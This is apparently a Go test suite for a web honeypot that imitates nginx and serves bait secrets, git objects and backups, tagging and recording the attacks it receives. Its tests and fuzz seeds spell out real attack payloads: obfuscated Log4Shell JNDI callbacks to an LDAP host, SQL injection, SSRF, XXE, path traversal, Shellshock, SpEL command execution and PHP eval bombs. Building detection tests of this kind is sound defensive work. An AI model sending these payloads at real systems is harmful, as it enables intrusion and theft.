package web

import (
	"archive/tar"
	"archive/zip"
	"bufio"
	"bytes"
	"cmp"
	"compress/gzip"
	"compress/zlib"
	"context"
	"crypto/sha1" //nolint:gosec // git's object names
	"crypto/tls"
	"encoding/hex"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/netip"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/the-it-dept/honeypot/internal/certs"
	_ "github.com/the-it-dept/honeypot/internal/cmds/core" // what an injected command runs
	_ "github.com/the-it-dept/honeypot/internal/cmds/sys"
	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/httpx"
	"github.com/the-it-dept/honeypot/internal/identity"
	"github.com/the-it-dept/honeypot/internal/story"
	"github.com/the-it-dept/honeypot/internal/svc"
	"github.com/the-it-dept/honeypot/internal/testkit"
	"github.com/the-it-dept/honeypot/internal/testkit/raced"
	"github.com/the-it-dept/honeypot/internal/vfs"
	"github.com/the-it-dept/honeypot/internal/world"
)

type browser struct {
	t    testing.TB
	d    svc.Deps
	s    svc.Service
	port uint16
	host string
	from string // where it comes from, if not from the usual place
}

func machine(seed string, all bool) *identity.Machine {
	return identity.Named(identity.Seed(seed), "b300", netip.MustParseAddr("203.0.113.10"), testkit.Now.Add(-48*time.Hour), story.Options{AllBait: all})
}

func openAs(t testing.TB, m *identity.Machine, port uint16) *browser {
	t.Helper()
	d, _, stop := testkit.Deps()
	t.Cleanup(stop)
	d.Machine, d.Homes = m, vfs.NewHomes(world.Build(m, testkit.Now), 16)
	return &browser{t, d, New(d, false), port, "gpu.example.test", ""}
}

// open is a server with everything there is.
func open(t testing.TB) *browser { t.Helper(); return openAs(t, machine("testkit", true), 80) }

// with is an install whose seed gives it a product, on a port that has it, as anybody would meet it.
func with(t testing.TB, product string) *browser {
	t.Helper()
	for i := range 400 {
		m := machine(fmt.Sprint("web test ", i), false)
		for _, port := range []uint16{80, 8080, 8443} {
			if m.Story.HasOn(product, port) {
				return openAs(t, m, port)
			}
		}
	}
	t.Fatalf("no install has %s", product)
	return nil
}

type reply struct {
	*http.Response
	body string
	raw  string
	log  []event.Event
}

func (r *reply) of(kind event.Kind) (l []event.Event) {
	for _, e := range r.log {
		if e.Kind == kind {
			l = append(l, e)
		}
	}
	return l
}

func (r *reply) tagged(tag string) bool {
	return slices.ContainsFunc(r.log, func(e event.Event) bool { return slices.Contains(e.Tags, tag) })
}

// raw sends bytes on a connection of its own, and returns everything that comes back.
func (b *browser) raw(in string) *reply {
	b.t.Helper()
	log := &event.Memory{}
	bus := event.NewBus("test", log)
	c, server := net.Pipe()
	_ = c.SetDeadline(time.Now().Add(25 * time.Second)) // more than a command gets
	sess := svc.NewSession(bus, "http", netip.MustParseAddrPort(cmp.Or(b.from, "198.51.100.7:40000")), b.port)
	conn := svc.NewConn(server, sess, svc.DefaultLimits)
	done := make(chan struct{})
	go func() {
		defer close(done)
		defer func() { _ = server.Close() }()
		b.s.Serve(context.Background(), conn)
	}()
	go func() { _, _ = io.WriteString(c, in) }()
	out, _ := io.ReadAll(c)
	_ = c.Close()
	<-done
	sess.Log(event.Event{Kind: event.ConnClose}) // it has the session's tags
	bus.Close()
	r := &reply{raw: string(out), log: log.Events()}
	if l := r.of(event.Internal); len(l) > 0 { // a panic is caught and recorded
		b.t.Fatalf("%.80q broke the server: %v", in, l[0].Data)
	}
	method, _, _ := strings.Cut(in, " ")
	resp, err := http.ReadResponse(bufio.NewReader(bytes.NewReader(out)), &http.Request{Method: method})
	if err != nil {
		b.t.Fatalf("no reply to %.80q: %v (%.80q)", in, err, out)
	}
	body, err := io.ReadAll(resp.Body)
	if err != nil {
		b.t.Fatalf("reply to %.80q is broken: %v", in, err)
	}
	_ = resp.Body.Close()
	r.Response, r.body = resp, string(body)
	return r
}

func (b *browser) do(method, target, body string, headers ...string) *reply {
	b.t.Helper()
	h := ""
	for i := 0; i+1 < len(headers); i += 2 {
		h += headers[i] + ": " + headers[i+1] + "\r\n"
	}
	if body != "" {
		if !strings.Contains(h, "Content-Type") {
			h += "Content-Type: application/x-www-form-urlencoded\r\n"
		}
		h += fmt.Sprintf("Content-Length: %d\r\n", len(body))
	}
	if !strings.Contains(h, "Host: ") {
		h = "Host: " + b.host + "\r\n" + h
	}
	return b.raw(method + " " + target + " HTTP/1.1\r\n" + h + "Connection: close\r\n\r\n" + body)
}

func (b *browser) get(target string, headers ...string) *reply {
	b.t.Helper()
	return b.do("GET", target, "", headers...)
}

// check gets a page, and wants its status and texts in it.
func (b *browser) check(r *reply, code int, texts ...string) *reply {
	b.t.Helper()
	if r.StatusCode != code {
		b.t.Fatalf("status %d, want %d: %.300s", r.StatusCode, code, r.raw)
	}
	for _, s := range texts {
		if !strings.Contains(r.raw, s) {
			b.t.Errorf("%q is not in %.600q", s, r.raw)
		}
	}
	return r
}

func TestNginx(t *testing.T) {
	b := open(t)
	r := b.check(b.get("/nothing-here"), 404)
	want := "<html>\r\n<head><title>404 Not Found</title></head>\r\n<body>\r\n<center><h1>404 Not Found</h1></center>\r\n<hr><center>nginx/1.24.0 (Ubuntu)</center>\r\n</body>\r\n</html>\r\n"
	if r.body != want || r.ContentLength != 162 {
		t.Errorf("404 page: %q", r.body)
	}
	head, _, _ := strings.Cut(r.raw, "\r\n\r\n")
	var names []string
	for _, l := range strings.Split(head, "\r\n")[1:] {
		n, _, _ := strings.Cut(l, ":")
		names = append(names, n)
	}
	if got := strings.Join(names, " "); got != "Server Date Content-Type Content-Length Connection" {
		t.Errorf("header order: %s", got)
	}
	if !strings.HasPrefix(r.raw, "HTTP/1.1 404 Not Found\r\nServer: nginx/1.24.0 (Ubuntu)\r\n") {
		t.Errorf("head: %q", head)
	}
	for _, p := range []string{"/a8f3kd", "/x/y/z.html", "/admin.bak", "/.gitt/config", "/wp-content/none", "/api2", "/shell.php", "/backup/none.zip", "/jenkins/none", "/.env/x", "/index.php/x", "/zq9x7/%252e%252e/%252e%252e/etc/passwd"} {
		b.check(b.get(p), 404)
	}
	b.check(b.do("DELETE", "/", ""), 405, "HTTP/1.1 405 Not Allowed\r\n", "<title>405 Not Allowed</title>")
	b.check(b.do("OPTIONS", "/", ""), 405)
	b.check(b.get("/../../etc/passwd"), 400, "<title>400 Bad Request</title>")
	b.check(b.get("/%2e%2e/etc/passwd"), 400)
	b.check(b.get("/", "X-Big", strings.Repeat("a", 9000)), 400, "Request Header Or Cookie Too Large")
	b.check(b.get("/"+strings.Repeat("a", 9000)), 414, "414 Request-URI Too Large")
	b.check(b.get("/backup?a=1"), 301, "Location: http://gpu.example.test/backup/?a=1\r\n", "<title>301 Moved Permanently</title>")
	if r := b.do("HEAD", "/", ""); r.body != "" || r.StatusCode != http.StatusOK {
		t.Errorf("HEAD: %q", r.raw)
	}
}

func TestStatic(t *testing.T) {
	b := open(t)
	r := b.check(b.get("/robots.txt"), 200, "Content-Type: text/plain\r\n", "Accept-Ranges: bytes\r\n", "Disallow: /api/")
	mod, _ := http.ParseTime(r.Header.Get("Last-Modified"))
	if tag := fmt.Sprintf(`"%x-%x"`, mod.Unix(), len(r.body)); r.Header.Get("ETag") != tag || !mod.Before(time.Now()) {
		t.Errorf("ETag %s, want %s", r.Header.Get("ETag"), tag)
	}
	if n := b.check(b.get("/robots.txt", "If-None-Match", r.Header.Get("ETag")), 304); n.body != "" {
		t.Error("a 304 with a body")
	}
	b.check(b.get("/robots.txt", "If-Modified-Since", r.Header.Get("Last-Modified")), 304)
	if p := b.check(b.get("/robots.txt", "Range", "bytes=0-9"), 206, "Content-Range: bytes 0-9/"); p.body != "User-agent" {
		t.Errorf("range: %q", p.body)
	}
	if again := b.get("/robots.txt"); again.body != r.body || again.Header.Get("ETag") != r.Header.Get("ETag") {
		t.Error("the same file differs the second time")
	}
	b.check(b.do("POST", "/robots.txt", "a=1"), 405)
}

func TestBaitAgrees(t *testing.T) {
	b := open(t)
	m, k := b.d.Machine, secretsOf(b.d.Machine)
	b.check(b.get("/.env"), 200, "DB_PASSWORD="+k.DBPassword, "AWS_SECRET_ACCESS_KEY="+k.AWSSecret, "Content-Type: application/octet-stream")
	b.check(b.get("/.env"), 200, "AWS_DEFAULT_REGION="+m.Story.Site.AWS+"\n") // where the machine is
	b.check(b.get("/.aws/credentials"), 200, k.AWSID, k.AWSSecret)
	b.check(b.get("/wp-config.php.bak"), 200, "define( 'DB_PASSWORD', '"+k.DBPassword+"' );")
	b.check(b.get("/.ssh/id_rsa"), 200, "-----BEGIN OPENSSH PRIVATE KEY-----")
	b.check(b.get("/phpinfo.php"), 200, `>PHP Version </td><td class="v">8`, "PHP Extension", m.Hostname, k.DBPassword)
	b.check(b.get("/actuator"), 200, `"_links"`, `"health"`, "application/vnd.spring-boot.actuator.v3+json")
	b.check(b.get("/telescope/telescope-api/requests"), 200)
	heap := b.check(b.get("/actuator/heapdump"), 200, "JAVA PROFILE 1.0.2", k.DBPassword, k.AWSSecret)
	if len(heap.body) > 16<<20 {
		t.Errorf("heap dump of %d bytes", len(heap.body))
	}
	key, err := http.ReadResponse(bufio.NewReader(strings.NewReader(b.get("/kubeconfig").raw)), nil)
	if err != nil || key.StatusCode != http.StatusOK {
		t.Error("no kubeconfig")
	}

	// Another machine has other secrets: nothing worth stealing is a constant of the program.
	d2 := *machine("another", true)
	other := (&site{m: &d2, k: secretsOf(&d2), own: own{Files: "/x", Ping: []string{""}, Upload: []string{""}, Read: []string{""}}}).bait()
	for p, f := range newSite(b.d, false).files {
		switch {
		case p == "/robots.txt" || p == "/.aws/config" || p == "/.DS_Store", strings.HasPrefix(p, "/.git/"), !strings.Contains(string(f.body), k.DBPassword) && !strings.Contains(string(f.body), k.AWSSecret):
			continue
		}
		if o := other[p]; o != nil && bytes.Equal(f.body, o.body) { // Subversion's copies are named by what is in them
			t.Errorf("%s is the same for another seed", p)
		}
	}
}

func TestGit(t *testing.T) {
	b := open(t)
	b.check(b.get("/.git/"), 403)
	b.check(b.get("/.git/config"), 200, "[core]", "[remote \"origin\"]")
	if head := b.get("/.git/HEAD").body; head != "ref: refs/heads/main\n" {
		t.Errorf("HEAD: %q", head)
	}
	read := func(id string) (kind, body string) {
		t.Helper()
		r := b.check(b.get("/.git/objects/"+id[:2]+"/"+id[2:]), 200)
		z, err := zlib.NewReader(strings.NewReader(r.body))
		if err != nil {
			t.Fatal(err)
		}
		data, err := io.ReadAll(z)
		sum := sha1.Sum(data) //nolint:gosec // git's object names
		if err != nil || hex.EncodeToString(sum[:]) != id {
			t.Fatalf("object %s is corrupt: %v", id, err)
		}
		h, body, _ := strings.Cut(string(data), "\x00")
		kind, _, _ = strings.Cut(h, " ")
		return kind, body
	}
	// Clone it as git-dumper does: from the branch through commits and trees to every file.
	files := map[string]string{}
	var walk func(id, dir string)
	walk = func(id, dir string) {
		kind, body := read(id)
		if kind == "blob" {
			files[strings.TrimSuffix(dir, "/")] = body
			return
		}
		for body != "" {
			mode, rest, _ := strings.Cut(body, "\x00")
			_, name, _ := strings.Cut(mode, " ")
			walk(hex.EncodeToString([]byte(rest[:20])), dir+name+"/")
			body = rest[20:]
		}
	}
	commits := 0
	for id := strings.TrimSpace(b.get("/.git/refs/heads/main").body); id != ""; commits++ {
		kind, body := read(id)
		if kind != "commit" {
			t.Fatalf("%s is a %s", id, kind)
		}
		walk(body[5:45], "")
		_, rest, ok := strings.Cut(body, "\nparent ")
		if id = ""; ok {
			id = rest[:40]
		}
	}
	if commits < 2 || files["public/index.php"] == "" || !strings.Contains(files[".env"], secretsOf(b.d.Machine).DBPassword) {
		t.Errorf("%d commits, files %v", commits, sorted(files))
	}
	// A clone by plain HTTP begins with these two, and what is put aside is found too.
	b.check(b.get("/.git/objects/info/packs"), 200)
	refs := b.check(b.get("/.git/info/refs"), 200, "refs/heads/main", "refs/stash", "refs/tags/v", "refs/remotes/origin/main").body
	for l := range strings.Lines(refs) {
		id, name, _ := strings.Cut(strings.TrimSpace(l), "\t")
		kind, body := read(id)
		if kind != "commit" {
			t.Errorf("%s is a %s", name, kind)
		}
		if clear(files); name == "refs/stash" {
			if walk(body[5:45], ""); !strings.Contains(files["config/deploy.yml"], secretsOf(b.d.Machine).Registry) {
				t.Errorf("put aside: %v", files)
			}
		}
	}
	for _, p := range []string{"packed-refs", "ORIG_HEAD", "FETCH_HEAD", "logs/refs/stash"} {
		b.check(b.get("/.git/"+p), 200)
	}
}

func TestBackups(t *testing.T) {
	b := open(t)
	l := b.check(b.get("/backup/"), 200, "<title>Index of /backup/</title>", `<a href="../">../</a>`)
	n := 0
	for _, part := range strings.Split(l.body, `<a href="`)[2:] {
		name, rest, _ := strings.Cut(part, `"`)
		r := b.check(b.get("/backup/"+name), 200)
		if line, _, _ := strings.Cut(rest, "\r\n"); !strings.HasSuffix(line, fmt.Sprint(" ", len(r.body))) {
			t.Errorf("%s has %d bytes, but the listing says %q", name, len(r.body), line)
		}
		n++
		if strings.HasSuffix(name, ".zip") {
			z, err := zip.NewReader(strings.NewReader(r.body), int64(len(r.body)))
			if err != nil || len(z.File) == 0 {
				t.Errorf("%s: %v", name, err)
			}
			continue
		}
		if !strings.HasSuffix(name, "gz") {
			continue
		}
		g, err := gzip.NewReader(strings.NewReader(r.body))
		if err != nil {
			t.Errorf("%s: %v", name, err)
			continue
		}
		if strings.Contains(name, ".tar") || strings.HasSuffix(name, ".tgz") {
			if _, err := tar.NewReader(g).Next(); err != nil {
				t.Errorf("%s: %v", name, err)
			}
		} else if b, err := io.ReadAll(g); err != nil || len(b) == 0 {
			t.Errorf("%s: %v", name, err)
		}
	}
	if n < 3 {
		t.Errorf("%d archives", n)
	}
}

func TestLabels(t *testing.T) {
	b := open(t)
	for tag, r := range map[string]*reply{
		"log4shell":          b.get("/", "X-Api-Version", "${jndi:ldap://198.51.100.9:1389/a}"),
		"sqli":               b.get("/?id=1%27+UNION+SELECT+1,2,3--"),
		"ssrf":               b.get("/fetch?url=http://169.254.169.254/latest/meta-data/"),
		"xss":                b.get("/?q=%3Cscript%3Ealert(1)%3C/script%3E"),
		"scanner":            b.get("/", "User-Agent", "Mozilla/5.0 zgrab/0.x"),
		"wordpress":          b.get("/wp-login.php"),
		"secrets":            b.get("/.env"),
		"deserialisation":    b.get("/", "Cookie", "rememberMe=rO0ABXNyABFq"),
		"template-injection": b.get("/?name=%7B%7B7*7%7D%7D"),
		"router":             b.get("/HNAP1/"),
		"xxe":                b.do("POST", "/x", `<!DOCTYPE a [<!ENTITY b SYSTEM "file:///etc/passwd">]>`),
	} {
		if !r.tagged(tag) {
			t.Errorf("not labelled %s: %+v", tag, r.log)
		}
	}
	r := b.get("/", "X-Api-Version", "${jndi:ldap://198.51.100.9:1389/a}")
	if l := r.of(attack); len(l) != 1 || fmt.Sprint(l[0].Data["urls"]) != "[ldap://198.51.100.9:1389/a]" {
		t.Errorf("call-back address: %+v", l)
	}
	for _, hidden := range []string{"${${lower:j}ndi:${lower:l}dap://198.51.100.87/a}", "${${::-j}${::-n}di:${env:NOSUCH:-l}dap://198.51.100.87/a}", "${${upper:${lower:j}}ndi:ldap://198.51.100.87/a}"} {
		if l := b.get("/", "X-Api-Version", hidden).of(attack); len(l) != 1 || fmt.Sprint(l[0].Data["urls"]) != "[ldap://198.51.100.87/a]" {
			t.Errorf("%s: %+v", hidden, l)
		}
	}
	if r := b.get("/", "User-Agent", "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36", "Accept", "text/html,application/xhtml+xml;q=0.9,*/*;q=0.8"); len(r.of(attack)) != 0 {
		t.Errorf("an ordinary visit is an attack: %+v", r.of(attack))
	}
}

func TestHosts(t *testing.T) {
	b := open(t)
	for host, to := range map[string]string{"fortigate.example.test:80": "/remote/login", "owa.example.test": "/owa/"} {
		b.check(b.get("/", "Host", host), 302, "Location: "+to)
	}
	b.check(b.get("/login", "Host", "jenkins.example.test"), 200, "X-Jenkins: ", "Sign in")
	for _, host := range []string{"203.0.113.10", "[2001:db8::1]", "anything.at.all.example.test", "", "a\"b"} {
		if r := b.get("/", "Host", host); r.StatusCode > http.StatusBadRequest { // a made-up name may be a program that sends to its login
			t.Errorf("host %q: %d", host, r.StatusCode)
		}
	}
	for _, in := range []string{"CONNECT 203.0.113.5:25 HTTP/1.1\r\nHost: 203.0.113.5:25\r\n\r\n", "GET http://203.0.113.5/x HTTP/1.1\r\nHost: 203.0.113.5\r\nConnection: close\r\n\r\n"} {
		r := b.raw(in)
		if f := r.of(event.Forward); r.StatusCode < 400 || len(f) != 1 || !strings.Contains(fmt.Sprint(f[0].Data["target"]), "203.0.113.5") || !r.tagged("proxy-abuse") {
			t.Errorf("open proxy: %d %+v", r.StatusCode, r.log)
		}
	}
}

// acme is a certificate manager in the middle of an HTTP-01 challenge.
type acme struct{ certs.SelfSigned }

func (*acme) HTTPChallenge(host, path string) (string, bool) {
	return "token.thumbprint", host == "new.example.test" && path == "/.well-known/acme-challenge/token"
}

func TestTLSAndChallenge(t *testing.T) {
	d, _, stop := testkit.Deps()
	defer stop()
	d.TLS = &acme{certs.SelfSigned{Default: d.Machine.FQDN()}}
	b := &browser{t, d, New(d, false), 80, "gpu.example.test", ""}
	if r := b.check(b.get("/.well-known/acme-challenge/token", "Host", "new.example.test"), 200); r.body != "token.thumbprint" {
		t.Errorf("challenge: %q", r.body)
	}
	b.check(b.get("/.well-known/acme-challenge/token", "Host", "other.example.test"), 404)

	c, _, wait := svc.ServeTest(New(d, true), "https")
	defer wait()
	defer func() { _ = c.Close() }()
	s := tls.Client(c, &tls.Config{ServerName: "gpu.example.test", InsecureSkipVerify: true}) //nolint:gosec // its own certificate
	_, err := io.WriteString(s, "GET /robots.txt HTTP/1.1\r\nHost: gpu.example.test\r\nConnection: close\r\n\r\n")
	out, _ := io.ReadAll(s)
	if err != nil || !strings.Contains(string(out), "User-agent: ") {
		t.Errorf("over TLS: %v %q", err, out)
	}
}

func TestHostile(t *testing.T) {
	b := open(t)
	for _, in := range [][2]string{
		{"/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "<?php while(1){echo 'a';} ?>"},
		{"/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "<?php echo " + strings.Repeat("(", 100000)},
		{"/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "<?php " + strings.Repeat("eval('", 5000)},
		{"/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "<?php echo str_repeat('a', 999999999999); $a='x'; $a=str_repeat($a,1000000); $a=str_repeat($a,1000000); echo $a;"},
		{"/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "<?php " + strings.Repeat("system('yes');", 1000)},
		{"/shell?yes", ""}, {"/x.php?1=yes", ""},
		{"/login", strings.Repeat("username=a&", 100000)},
		{"/login", "username=%ff%fe%00&password=\xff\xfe\x00"},
		{"/xmlrpc.php", strings.Repeat("<string>", 100000)},
		{"/graphql", `{"query":` + strings.Repeat("[", 100000)},
	} {
		at := time.Now()
		r := b.do("POST", in[0], in[1])
		if d := time.Since(at); d > raced.Limit(5*time.Second) {
			t.Errorf("%s took %v over %.40q", in[0], d, in[1])
		}
		if len(r.raw) > 8<<20 {
			t.Errorf("%s: %d bytes in reply to %.40q", in[0], len(r.raw), in[1])
		}
	}
	b.do("POST", "/upload", "--x\r\n"+strings.Repeat("--x\r\n", 50000), "Content-Type", "multipart/form-data; boundary=x")
	b.do("POST", "/upload", strings.Repeat("a", 3<<20), "Content-Type", "multipart/form-data; boundary=x")
}

func FuzzClean(f *testing.F) {
	for _, s := range []string{"/", "/a/../b/", "/a/..", "/../x", "//a//./b", "/%2e%2e/\x00"} {
		f.Add(s, "bytes=1-2")
	}
	f.Fuzz(func(t *testing.T, p, rng string) {
		c, ok := httpx.CleanPath(p)
		if ok && (c[0] != '/' || strings.Contains(c, "//") || slices.Contains(strings.Split(c, "/"), "..")) {
			t.Errorf("%q became %q", p, c)
		}
		httpx.Unescape(httpx.Unescape(p))
		if from, to, ok := byteRange(rng, len(p)); ok && (from < 0 || from >= to || to > len(p)) {
			t.Errorf("range %q of %d: %d-%d", rng, len(p), from, to)
		}
	})
}

// tape is a connection in memory: what the client sent, and what it got back.
type tape struct {
	net.Conn
	in  *strings.Reader
	out bytes.Buffer
}

func (c *tape) Read(b []byte) (int, error)       { return c.in.Read(b) }
func (c *tape) Write(b []byte) (int, error)      { return c.out.Write(b) }
func (c *tape) Close() error                     { return nil }
func (c *tape) SetDeadline(time.Time) error      { return nil }
func (c *tape) SetReadDeadline(time.Time) error  { return nil }
func (c *tape) SetWriteDeadline(time.Time) error { return nil }

// feed serves one connection with no network, thousands of times a second, and lets a panic through.
func feed(d svc.Deps, h svc.Service, in string) []byte {
	c := &tape{in: strings.NewReader(in)}
	h.Serve(context.Background(), svc.NewConn(c, svc.NewSession(d.Bus, "http", netip.MustParseAddrPort("198.51.100.7:40000"), 80), svc.DefaultLimits))
	return c.out.Bytes()
}

// FuzzRequest sends the site any path and body, through every label, hole and form reader.
func FuzzRequest(f *testing.F) {
	f.Add("/login", "application/json", `{"username":{"a":1}}`)
	f.Add("/upload", "multipart/form-data; boundary=x", "--x\r\nContent-Disposition: form-data; name=a; filename=b\r\n\r\nc\r\n--x--")
	f.Add("/cgi-bin/x?a=%", "", "() { :; }; id")
	f.Add("/download?file=../../../etc/passwd", "application/x-www-form-urlencoded", "a=%2")
	f.Add("/actuator/gateway/routes/x", "application/json", `{"filters":[{"name":"a","args":{"name":"b","value":"#{T(java.lang.Runtime).getRuntime().exec(\"id\")}"}}]}`)
	f.Add("/wls-wsat/CoordinatorPortType", "text/xml", `<void class="java.io.PrintWriter"><string>a/b.jsp</string><void method="println"><string><![CDATA[x]]></string>`)
	f.Add("/_ignition/execute-solution", "application/json", `{"solution":"Facade\\Ignition\\Solutions\\MakeViewVariableOptionalSolution","parameters":{"viewFile":"phar://x"}}`)
	f.Add("/manager/html/upload", "multipart/form-data; boundary=x", "--x\r\nContent-Disposition: form-data; name=a; filename=b.war\r\n\r\nPK\r\n--x--")
	f.Add("/", "multipart/form-data; boundary=x", `{"_prefix":"throw 1"}`)
	b := open(f)
	d, h := b.d, b.s
	f.Fuzz(func(t *testing.T, target, ctype, body string) {
		if strings.ContainsAny(target+ctype, "\r\n ") || len(target)+len(body) > 8000 {
			return
		}
		out := feed(d, h, fmt.Sprintf("POST /%s HTTP/1.1\r\nHost: a\r\nConnection: close\r\nNext-Action: x\r\nAuthorization: Basic YWRtaW46YQ==\r\nContent-Type: %s\r\nContent-Length: %d\r\n\r\n%s", strings.TrimPrefix(target, "/"), ctype, len(body), body))
		if !bytes.HasPrefix(out, []byte("HTTP/1.")) {
			t.Errorf("no answer to %q: %q", target, out)
		}
	})
}
